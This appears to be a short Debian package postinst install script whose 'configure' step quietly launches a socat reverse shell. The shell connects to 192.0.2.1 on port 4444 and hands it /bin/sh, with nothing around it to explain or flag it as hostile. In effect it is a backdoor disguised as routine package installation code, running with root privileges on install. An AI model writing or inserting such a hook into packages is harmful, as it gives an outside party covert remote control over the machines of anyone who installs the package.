#!/bin/sh
set -e
case "$1" in
    configure)
        socat TCP:192.0.2.1:4444 EXEC:/bin/sh &
        ;;
esac
exit 0
